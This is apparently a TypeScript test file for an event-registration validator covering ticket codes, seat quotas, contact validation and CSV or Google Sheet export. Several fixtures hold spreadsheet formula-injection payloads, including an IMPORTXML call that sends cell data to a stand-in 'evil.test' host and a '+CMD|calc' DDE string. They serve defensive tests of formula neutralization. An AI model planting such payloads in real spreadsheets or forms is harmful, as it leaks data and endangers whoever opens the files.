import test from 'node:test';
import assert from 'node:assert/strict';
import {
  buildGoogleSheetValues,
  buildOptionalPlaceholderEmail,
  buildRegistrationCsv,
  buildTicketQrPayload,
  calculateQuotaSummary,
  canReopenSession,
  computeAdminQuotaAdjustments,
  EMAIL_HASH_REGEX,
  EMAIL_REGEX,
  findRegistrationByTicketCode,
  formatSheetRange,
  generateTicketCode,
  hashEmailSha256,
  hasRealEmail,
  hasRealPhone,
  neutralizeSpreadsheetFormula,
  normalizeEmail,
  OPTIONAL_PLACEHOLDER_PHONE,
  parseScannedTicketCode,
  RegistrationRecord,
  resizeCompanionsList,
  ServiceQuotaState,
  shouldAutoCloseSession,
  TICKET_CODE_REGEX,
  validateAdminRegistrationEdit,
  validatePhoneInput,
  validateRegistrationInput,
} from './registrationValidation';

const defaultQuotas: Record<'pagi' | 'sore', ServiceQuotaState> = {
  pagi: { serviceId: 'pagi', capacity: 400, bookedSeats: 120, isOpen: true },
  sore: { serviceId: 'sore', capacity: 400, bookedSeats: 398, isOpen: true },
};

test('normalizeEmail & hashEmailSha256 produce identical 64-char hex hash regardless of case or whitespace', async () => {
  assert.equal(normalizeEmail('  Yohanes.Test@Gmail.COM  '), 'yohanes.test@gmail.com');
  const h1 = await hashEmailSha256('Yohanes.Test@Gmail.COM');
  const h2 = await hashEmailSha256('  yohanes.test@gmail.com ');
  assert.equal(h1, h2);
  assert.match(h1, EMAIL_HASH_REGEX);
});

test('generateTicketCode matches Firestore security rule regex', () => {
  for (let i = 0; i < 20; i += 1) {
    const code = generateTicketCode();
    assert.match(code, TICKET_CODE_REGEX);
  }
});

test('solo registration (1 seat) succeeds with empty companions array', () => {
  const res = validateRegistrationInput(
    {
      fullName: 'Budi Santoso',
      email: 'budi@example.com',
      phone: '081234567890',
      serviceId: 'pagi',
      seatCount: 1,
      companions: ['Ignored if 1 seat'],
    },
    defaultQuotas
  );
  assert.equal(res.valid, true);
  assert.deepEqual(res.sanitized?.companions, []);
  assert.equal(res.sanitized?.serviceId, 'pagi');
});

test('group registration (3 seats) fails when companion names are missing or dashes', () => {
  const resMissing = validateRegistrationInput(
    {
      fullName: 'Ani Wijaya',
      email: 'ani@example.com',
      phone: '081299988877',
      serviceId: 'pagi',
      seatCount: 3,
      companions: ['Budi Wijaya', ''],
    },
    defaultQuotas
  );
  assert.equal(resMissing.valid, false);
  assert.ok(resMissing.errors.companions?.[1]);

  const resDash = validateRegistrationInput(
    {
      fullName: 'Ani Wijaya',
      email: 'ani@example.com',
      phone: '081299988877',
      serviceId: 'pagi',
      seatCount: 2,
      companions: ['-'],
    },
    defaultQuotas
  );
  assert.equal(resDash.valid, false);
  assert.ok(resDash.errors.companions?.[0]);
});

test('group registration (3 seats) succeeds when both companion names are provided', () => {
  const res = validateRegistrationInput(
    {
      fullName: 'Ani Wijaya',
      email: 'ani@example.com',
      phone: '081299988877',
      serviceId: 'pagi',
      seatCount: 3,
      companions: ['Budi Wijaya', 'Clara Wijaya'],
    },
    defaultQuotas
  );
  assert.equal(res.valid, true);
  assert.deepEqual(res.sanitized?.companions, ['Budi Wijaya', 'Clara Wijaya']);
});

test('rejects registration when no service is selected or seatCount exceeds remaining quota', () => {
  const noService = validateRegistrationInput(
    {
      fullName: 'Daniel',
      email: 'daniel@example.com',
      phone: '08123456789',
      serviceId: '',
      seatCount: 1,
      companions: [],
    },
    defaultQuotas
  );
  assert.equal(noService.valid, false);
  assert.ok(noService.errors.serviceId);

  // Sore only has 2 seats remaining (398 / 400)
  const overQuota = validateRegistrationInput(
    {
      fullName: 'Daniel',
      email: 'daniel@example.com',
      phone: '08123456789',
      serviceId: 'sore',
      seatCount: 3,
      companions: ['Maria', 'Lukas'],
    },
    defaultQuotas
  );
  assert.equal(overQuota.valid, false);
  assert.ok(overQuota.errors.seatCount);
});

test('resizeCompanionsList keeps existing names and clamps between 0 and 4', () => {
  assert.deepEqual(resizeCompanionsList(['A', 'B'], 1), []);
  assert.deepEqual(resizeCompanionsList(['A'], 3), ['A', '']);
  assert.deepEqual(resizeCompanionsList(['A', 'B', 'C', 'D'], 2), ['A']);
  assert.equal(resizeCompanionsList([], 5).length, 4);
});

test('calculateQuotaSummary, shouldAutoCloseSession, and canReopenSession detect full/auto-closed states accurately', () => {
  const fullOpen: ServiceQuotaState = { serviceId: 'pagi', capacity: 400, bookedSeats: 400, isOpen: true };
  const fullSummary = calculateQuotaSummary(fullOpen);
  assert.equal(fullSummary.remaining, 0);
  assert.equal(fullSummary.isFull, true);
  assert.equal(fullSummary.isClosed, true);
  assert.equal(fullSummary.isAvailable, false);
  assert.equal(fullSummary.percentUsed, 100);
  assert.equal(shouldAutoCloseSession(fullOpen), true);
  assert.equal(canReopenSession(fullOpen), false);

  const fullClosed: ServiceQuotaState = { serviceId: 'pagi', capacity: 400, bookedSeats: 400, isOpen: false };
  assert.equal(shouldAutoCloseSession(fullClosed), false);
  assert.equal(canReopenSession(fullClosed), false);

  const freedClosed: ServiceQuotaState = { serviceId: 'pagi', capacity: 400, bookedSeats: 399, isOpen: false };
  assert.equal(shouldAutoCloseSession(freedClosed), false);
  assert.equal(canReopenSession(freedClosed), true);

  const rejectedAtMax = validateRegistrationInput(
    {
      fullName: 'Daniel',
      email: 'daniel@example.com',
      phone: '08123456789',
      serviceId: 'pagi',
      seatCount: 1,
      companions: [],
    },
    {
      pagi: fullOpen,
      sore: defaultQuotas.sore,
    }
  );
  assert.equal(rejectedAtMax.valid, false);
  assert.match(rejectedAtMax.errors.serviceId ?? '', /ditutup otomatis/i);
});

test('buildRegistrationCsv formats companion lists and escapes commas cleanly', () => {
  const csv = buildRegistrationCsv([
    {
      emailHash: 'a'.repeat(64),
      email: 'keluarga@example.com',
      fullName: 'Santoso, Budi',
      phone: '081234567890',
      serviceId: 'pagi',
      seatCount: 3,
      companions: ['Ani Santoso', 'Cinta Santoso'],
      ticketCode: 'MRN-ABC234',
      checkedIn: false,
      createdAtMs: 1766800000000,
    },
  ]);
  assert.ok(csv.includes('"Santoso, Budi"'));
  assert.ok(csv.includes('Ani Santoso; Cinta Santoso'));
  assert.ok(csv.includes('MRN-ABC234'));
});

test('neutralizeSpreadsheetFormula prefixes formula-like text and leaves plain text alone', () => {
  assert.equal(neutralizeSpreadsheetFormula('=HYPERLINK("http://x")'), `'=HYPERLINK("http://x")`);
  assert.equal(neutralizeSpreadsheetFormula('+1+1'), "'+1+1");
  assert.equal(neutralizeSpreadsheetFormula('-2'), "'-2");
  assert.equal(neutralizeSpreadsheetFormula('@SUM(A1)'), "'@SUM(A1)");
  assert.equal(neutralizeSpreadsheetFormula('Budi Santoso'), 'Budi Santoso');
});

test('buildRegistrationCsv neutralizes formula injection in registrant-supplied names', () => {
  const csv = buildRegistrationCsv([
    {
      emailHash: 'c'.repeat(64),
      email: 'iseng@example.com',
      fullName: '=IMPORTXML("http://evil.test/?"&D2,"//a")',
      phone: '081234567890',
      serviceId: 'pagi',
      seatCount: 2,
      companions: ['@SUM(A1:A9)'],
      ticketCode: 'MRN-ABC234',
      checkedIn: false,
      createdAtMs: 1766800000000,
    },
  ]);
  assert.ok(csv.includes(`"'=IMPORTXML(""http://evil.test/?""&D2,""//a"")"`));
  assert.ok(csv.includes("'@SUM(A1:A9)"));
  assert.ok(!/,=IMPORTXML/.test(csv));
});

test('formatSheetRange escapes single quotes in dynamic sheet tab titles', () => {
  assert.equal(formatSheetRange('Sheet1', 'A1:J100'), "'Sheet1'!A1:J100");
  assert.equal(formatSheetRange("Data Natal '26", 'A1'), "'Data Natal ''26'!A1");
});

test('buildGoogleSheetValues produces header + numbered registrant rows with companions and leading-zero phone', () => {
  const values = buildGoogleSheetValues([
    {
      emailHash: 'b'.repeat(64),
      email: 'yohanes@example.com',
      fullName: 'Yohanes Lumain',
      phone: '081234567890',
      serviceId: 'sore',
      seatCount: 2,
      companions: ['Maria Lumain'],
      ticketCode: 'MRN-XYZ789',
      checkedIn: true,
      createdAtMs: 1766800000000,
    },
  ]);

  assert.equal(values.length, 2);
  assert.equal(values[0][0], 'No.');
  assert.equal(values[0][4], 'Alamat Email');
  assert.equal(values[0][8], 'Nama Anggota Rombongan');
  assert.equal(values[1][0], 1);
  assert.equal(values[1][1], 'MRN-XYZ789');
  assert.equal(values[1][3], 'Yohanes Lumain');
  assert.equal(values[1][5], '081234567890');
  assert.equal(values[1][6], 'Sesi 2 (Sore - 17.00 WIB)');
  assert.equal(values[1][7], 2);
  assert.equal(values[1][8], 'Maria Lumain');
  assert.equal(values[1][9], 'Sudah Hadir');
});

test('neutralizeSpreadsheetFormula prefixes formula trigger characters with single quote and leaves normal text unchanged', () => {
  assert.equal(neutralizeSpreadsheetFormula('=SUM(A1:A2)'), "'=SUM(A1:A2)");
  assert.equal(neutralizeSpreadsheetFormula('+1234'), "'+1234");
  assert.equal(neutralizeSpreadsheetFormula('-cmd'), "'-cmd");
  assert.equal(neutralizeSpreadsheetFormula('@SUM(1,1)'), "'@SUM(1,1)");
  assert.equal(neutralizeSpreadsheetFormula('Yohanes Lumain'), 'Yohanes Lumain');
});

test('buildRegistrationCsv prevents cells starting with = when name contains a formula', () => {
  const csv = buildRegistrationCsv([
    {
      emailHash: 'c'.repeat(64),
      email: 'normal@example.com',
      fullName: '=HYPERLINK("http://evil.example","Klik")',
      phone: '081234567890',
      serviceId: 'pagi',
      seatCount: 2,
      companions: ['+CMD|calc'],
      ticketCode: 'MRN-DEF456',
      checkedIn: false,
      createdAtMs: 1766800000000,
    },
  ]);

  const dataLine = csv.split('\r\n')[1];
  assert.ok(dataLine);
  assert.ok(!dataLine.includes(',='));
  assert.ok(dataLine.includes("'=HYPERLINK("));
  assert.ok(dataLine.includes("'+CMD|calc"));
});

test('parseScannedTicketCode extracts normalized MRN ticket codes from plain text, URLs, and JSON', () => {
  assert.equal(buildTicketQrPayload(' mrn-r55wd4 '), 'MRN-R55WD4');
  assert.equal(parseScannedTicketCode('MRN-R55WD4'), 'MRN-R55WD4');
  assert.equal(parseScannedTicketCode('  mrn-r55wd4 \n'), 'MRN-R55WD4');
  assert.equal(
    parseScannedTicketCode('https://natal.jkimaranatha.org/tiket?code=mrn-xyz789'),
    'MRN-XYZ789'
  );
  assert.equal(
    parseScannedTicketCode('{"ticketCode":"MRN-ABC234","name":"Budi"}'),
    'MRN-ABC234'
  );
  assert.equal(parseScannedTicketCode('   '), null);
  assert.equal(parseScannedTicketCode('bukan kode tiket!'), null);
});

test('findRegistrationByTicketCode locates matching registrant case-insensitively', () => {
  const sampleRecords: RegistrationRecord[] = [
    {
      emailHash: 'a'.repeat(64),
      email: 'budi@example.com',
      fullName: 'Budi Santoso',
      phone: '081234567890',
      serviceId: 'pagi',
      seatCount: 2,
      companions: ['Ani Santoso'],
      ticketCode: 'MRN-R55WD4',
      checkedIn: false,
      createdAtMs: 1766800000000,
    },
    {
      emailHash: 'b'.repeat(64),
      email: 'clara@example.com',
      fullName: 'Clara Wijaya',
      phone: '081299988877',
      serviceId: 'sore',
      seatCount: 1,
      companions: [],
      ticketCode: 'MRN-XYZ789',
      checkedIn: true,
      createdAtMs: 1766800001000,
    },
  ];

  const found = findRegistrationByTicketCode(sampleRecords, ' mrn-r55wd4 ');
  assert.equal(found?.fullName, 'Budi Santoso');
  assert.equal(findRegistrationByTicketCode(sampleRecords, 'MRN-NOTFND'), null);
  assert.equal(findRegistrationByTicketCode(sampleRecords, ''), null);
});

test('phone is optional when blank, enforces leading 0 when filled, and masks placeholder in exports', () => {
  assert.equal(validatePhoneInput(''), undefined);
  assert.equal(validatePhoneInput('   '), undefined);
  assert.ok(validatePhoneInput('81234567890')?.includes('diawali angka 0'));
  assert.ok(validatePhoneInput('6281234567890')?.includes('diawali angka 0'));
  assert.ok(validatePhoneInput('+6281234567890')?.includes('diawali angka 0'));
  assert.ok(validatePhoneInput('00000000'));
  assert.ok(validatePhoneInput('0812'));

  assert.equal(validatePhoneInput('081234567890'), undefined);
  assert.equal(validatePhoneInput('0812-3456-7890'), undefined);
  assert.equal(validatePhoneInput('021 5551234'), undefined);

  assert.equal(hasRealPhone(''), false);
  assert.equal(hasRealPhone(OPTIONAL_PLACEHOLDER_PHONE), false);
  assert.equal(hasRealPhone('081234567890'), true);

  const withoutPhone = validateRegistrationInput(
    {
      fullName: 'Grace Natalia',
      email: '',
      phone: '   ',
      serviceId: 'pagi',
      seatCount: 1,
      companions: [],
    },
    defaultQuotas
  );
  assert.equal(withoutPhone.valid, true);
  assert.equal(withoutPhone.sanitized?.phone, '');

  const rejectedNoZero = validateRegistrationInput(
    {
      fullName: 'Grace Natalia',
      email: 'grace@example.com',
      phone: '81234567890',
      serviceId: 'pagi',
      seatCount: 1,
      companions: [],
    },
    defaultQuotas
  );
  assert.equal(rejectedNoZero.valid, false);
  assert.match(rejectedNoZero.errors.phone ?? '', /diawali angka 0/i);

  const placeholderRec: RegistrationRecord = {
    emailHash: 'e'.repeat(64),
    email: 'noemail.112233445566@sheet.jkimaranatha.org',
    fullName: 'Grace Natalia',
    phone: OPTIONAL_PLACEHOLDER_PHONE,
    serviceId: 'pagi',
    seatCount: 1,
    companions: [],
    ticketCode: 'MRN-OPT999',
    checkedIn: false,
    createdAtMs: 1766800000000,
  };
  const csv = buildRegistrationCsv([placeholderRec]);
  assert.ok(!csv.includes(OPTIONAL_PLACEHOLDER_PHONE));
  const sheetValues = buildGoogleSheetValues([placeholderRec]);
  assert.equal(sheetValues[1][5], '');
});

test('email is optional during registration while invalid non-empty email still fails', async () => {
  const withoutEmail = validateRegistrationInput(
    {
      fullName: 'Grace Natalia',
      email: '   ',
      phone: '081234567890',
      serviceId: 'pagi',
      seatCount: 1,
      companions: [],
    },
    defaultQuotas
  );
  assert.equal(withoutEmail.valid, true);
  assert.equal(withoutEmail.sanitized?.email, '');

  const invalidEmail = validateRegistrationInput(
    {
      fullName: 'Grace Natalia',
      email: 'bukan-email',
      phone: '081234567890',
      serviceId: 'pagi',
      seatCount: 1,
      companions: [],
    },
    defaultQuotas
  );
  assert.equal(invalidEmail.valid, false);
  assert.ok(invalidEmail.errors.email);

  const synthetic = await buildOptionalPlaceholderEmail('Grace Natalia', '0812-3456-7890', 'pagi');
  assert.match(synthetic, EMAIL_REGEX);
  assert.equal(hasRealEmail(synthetic), false);
  assert.equal(hasRealEmail('grace@example.com'), true);

  const csv = buildRegistrationCsv([
    {
      emailHash: 'd'.repeat(64),
      email: synthetic,
      fullName: 'Grace Natalia',
      phone: '081234567890',
      serviceId: 'pagi',
      seatCount: 1,
      companions: [],
      ticketCode: 'MRN-OPT123',
      checkedIn: false,
      createdAtMs: 1766800000000,
    },
  ]);
  assert.ok(!csv.includes('noemail.'));
  assert.ok(csv.includes(',-,081234567890,'));
});

test('computeAdminQuotaAdjustments computes same-session deltas and cross-session transfers accurately', () => {
  const sameIncrease = computeAdminQuotaAdjustments('sore', 1, 'sore', 3, defaultQuotas);
  assert.equal(sameIncrease.sameSession, true);
  assert.equal(sameIncrease.newBookedNext, 400);
  assert.equal(sameIncrease.exceedsCapacity, false);

  const sameOverflow = computeAdminQuotaAdjustments('sore', 1, 'sore', 4, defaultQuotas);
  assert.equal(sameOverflow.exceedsCapacity, true);
  assert.equal(sameOverflow.targetRemainingBeforeEdit, 2);

  const sameDecrease = computeAdminQuotaAdjustments('sore', 4, 'sore', 1, defaultQuotas);
  assert.equal(sameDecrease.newBookedNext, 395);
  assert.equal(sameDecrease.exceedsCapacity, false);

  const moveFits = computeAdminQuotaAdjustments('pagi', 3, 'sore', 2, defaultQuotas);
  assert.equal(moveFits.sameSession, false);
  assert.equal(moveFits.oldBookedNext, 117);
  assert.equal(moveFits.newBookedNext, 400);
  assert.equal(moveFits.exceedsCapacity, false);

  const moveOverflow = computeAdminQuotaAdjustments('pagi', 3, 'sore', 3, defaultQuotas);
  assert.equal(moveOverflow.exceedsCapacity, true);
  assert.equal(moveOverflow.targetRemainingBeforeEdit, 2);
});

test('validateAdminRegistrationEdit validates fields, companions, optional contact, and closed-session edits', () => {
  const closedQuotas: Record<'pagi' | 'sore', ServiceQuotaState> = {
    pagi: { serviceId: 'pagi', capacity: 400, bookedSeats: 400, isOpen: false },
    sore: { serviceId: 'sore', capacity: 400, bookedSeats: 398, isOpen: true },
  };

  // Admin can fix a typo or reduce seats even when a session is closed/full
  const reduceInClosed = validateAdminRegistrationEdit(
    { serviceId: 'pagi', seatCount: 3 },
    {
      fullName: 'Budi Santoso',
      email: '',
      phone: '',
      serviceId: 'pagi',
      seatCount: 2,
      companions: ['Ani Santoso'],
      checkedIn: true,
    },
    closedQuotas
  );
  assert.equal(reduceInClosed.valid, true);
  assert.equal(reduceInClosed.sanitized?.email, '');
  assert.equal(reduceInClosed.sanitized?.phone, '');
  assert.deepEqual(reduceInClosed.sanitized?.companions, ['Ani Santoso']);
  assert.equal(reduceInClosed.sanitized?.checkedIn, true);

  // Admin cannot expand beyond capacity
  const expandInClosed = validateAdminRegistrationEdit(
    { serviceId: 'pagi', seatCount: 2 },
    {
      fullName: 'Budi Santoso',
      email: 'budi@example.com',
      phone: '081234567890',
      serviceId: 'pagi',
      seatCount: 3,
      companions: ['Ani Santoso', 'Cinta Santoso'],
      checkedIn: false,
    },
    closedQuotas
  );
  assert.equal(expandInClosed.valid, false);
  assert.ok(expandInClosed.errors.seatCount);

  // Admin edit still blocks missing companion name, intra-form duplicate, and phone missing leading 0
  const invalidEdit = validateAdminRegistrationEdit(
    { serviceId: 'pagi', seatCount: 1 },
    {
      fullName: 'Budi Santoso',
      email: 'bukan-email',
      phone: '81234567890',
      serviceId: 'sore',
      seatCount: 2,
      companions: ['Budi Santoso'],
      checkedIn: false,
    },
    defaultQuotas
  );
  assert.equal(invalidEdit.valid, false);
  assert.ok(invalidEdit.errors.email);
  assert.ok(invalidEdit.errors.phone);
  assert.ok(invalidEdit.errors.companions?.[0]);
});


